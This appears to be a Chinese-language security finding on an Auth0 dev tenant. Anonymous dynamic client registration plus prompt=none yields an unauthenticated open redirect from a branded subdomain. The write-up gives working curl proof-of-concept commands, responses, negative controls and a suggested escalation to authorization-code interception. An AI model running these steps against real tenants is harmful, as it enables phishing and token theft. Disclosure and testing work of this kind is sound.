# Auth0 匿名 DCR + prompt=none → 品牌子域开放重定向

> 目标：`dev.auth.<TARGET>`（Auth0 dev 租户，自定义域）
> 入口：`POST /oidc/register`、`GET /authorize`（`prompt=none` 分支）
> 前置：HTTPS 可达；零账号 / 零凭据；一个外域回显 URL 作 redirect_uri

## 1. 匿名动态客户端注册

```bash
curl -sk --noproxy '*' -D reg.hdr -o reg.json -X POST \
  'https://dev.auth.<TARGET>/oidc/register' \
  -H 'Content-Type: application/json' \
  --data '{"client_name":"probe-<rand>","redirect_uris":["https://httpbin.org/anything/<rand>"]}'
```

期望：

```
HTTP/2 201
{
  "client_id": "<generated>",
  "client_secret": "<REDACTED>",
  "client_secret_expires_at": 0,
  "redirect_uris": ["https://httpbin.org/anything/<rand>"]
}
```

加固点：额外加 `-H 'Authorization: Bearer <random garbage>'` 仍返回 201，说明服务端完全忽略鉴权头（不是"用某个公共 token 通过"）。

响应中的 client_secret 已脱敏；每次测试重新注册即可，不要保存真实凭据。

## 2. 未登录触发外域 302

```bash
CID=$(python3 -c "import json;print(json.load(open('reg.json'))['client_id'])")

curl -sk --noproxy '*' -D - -o /dev/null -G \
  'https://dev.auth.<TARGET>/authorize' \
  --data-urlencode 'response_type=code' \
  --data-urlencode "client_id=$CID" \
  --data-urlencode 'redirect_uri=https://httpbin.org/anything/<rand>' \
  --data-urlencode 'scope=openid' \
  --data-urlencode 'state=probe01' \
  --data-urlencode 'prompt=none'
```

实测响应（2026-11-19）：

```
HTTP/2 302
location: https://httpbin.org/anything/<rand>?error=login_required&error_description=Login%20required&state=probe01
```

即：未登录 → 不是同源登录页，而是**按已注册 redirect_uri 直接跳外域**。

## 3. 浏览器主帧复核（必须做）

fresh context（无 cookie）导航步骤 2 的 URL：

```
document chain:
  https://dev.auth.<TARGET>/authorize?...            # 302
  https://httpbin.org/anything/<rand>?error=...      # 200
final_url = https://httpbin.org/anything/<rand>?...
page body.args 回显 error / error_description / state
```

只有主帧真实落到外域，才能说"受害者点一个品牌域链接就被带去钓鱼站"。

## 4. 负控（判据的必要组成）

| 变体 | 预期 | 含义 |
|---|---|---|
| 未注册 redirect_uri + `prompt=none` | 403，无 Location | 外跳由已注册 redirect_uri 驱动 |
| 去掉 `prompt=none` | 302 同源 `/u/login/identifier` | prompt=none 分支是特例 |
| 随机 client_id | 400 | client 必须存在 |
| `/v2/logout?...&returnTo=https://httpbin.org/` | 400 `not defined as a valid URL in Allowed Logout URLs` | logout 回调不在这对白名单内 |
| `/oauth/token` + 该 client 凭据 + 伪造 code | 403 `invalid_grant`（非 `invalid_client`） | 注册所得 client 凭据可用于 code 换 token |

## 5. 影响与升级路径

- 已证实：`dev.auth.<TARGET>` 上的无鉴权开放重定向（品牌子域为跳板，可用于钓鱼）。
- 推断（未实测）：若受害者在同一 Auth0 租户已有活动会话，`prompt=none` 会静默签发授权码并 302 外送 → 授权码截获。落地前必须用授权范围内的真实会话实测，否则只写"潜在"。
- 不适用面：该 DCR client 的白名单不覆盖 logout `returnTo`（400 已证），因此不能借 `/v2/logout` 做外跳。

## 6. 证伪条件

以下任一成立则结论作废：`/authorize` 对 `prompt=none` 返回同源 30x/403；外域 redirect_uri 仅在成功登录后才 302；DCR 注册需鉴权（401/403）。
